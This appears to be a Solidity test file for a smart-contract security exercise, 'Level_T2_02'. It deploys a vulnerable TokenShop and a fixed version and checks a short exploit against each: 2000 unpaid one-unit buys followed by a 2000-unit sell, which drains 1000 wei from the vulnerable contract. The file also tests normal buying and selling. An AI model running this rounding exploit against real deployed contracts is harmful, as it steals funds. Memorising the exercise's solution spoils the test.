// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {TokenShop} from "../src/TokenShop.sol";
import {TokenShopFixed} from "../src/TokenShopFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function load(address, bytes32) external view returns (bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IT { function buy(uint256) external payable; function sell(uint256) external; }
contract Level_T2_02_Test {
    receive() external payable {}
    function _deploy(bool f) internal returns (IT t) { t = f ? IT(address(new TokenShopFixed{value: 1 ether}())) : IT(address(new TokenShop{value: 1 ether}())); }
    function exploitExt(IT t) external { for (uint256 i; i < 2000; i++) t.buy(1); t.sell(2000); }
    function test_exploitWorksOnVulnerable() public { IT t = _deploy(false); uint256 b = address(this).balance; this.exploitExt(t); require(address(this).balance == b + 1000, "2000 free token units sold for 1000 wei"); }
    function test_exploitFailsOnFixed() public { IT t = _deploy(true); uint256 b = address(this).balance; try this.exploitExt(t) {} catch {} require(address(this).balance == b, "nothing for free"); }
    function _normal(IT t) internal { t.buy{value: 1 ether}(2e18); require(address(t).balance == 2 ether, "paid"); uint256 b = address(this).balance; t.sell(1e18); require(address(this).balance == b + 0.5 ether, "sold"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
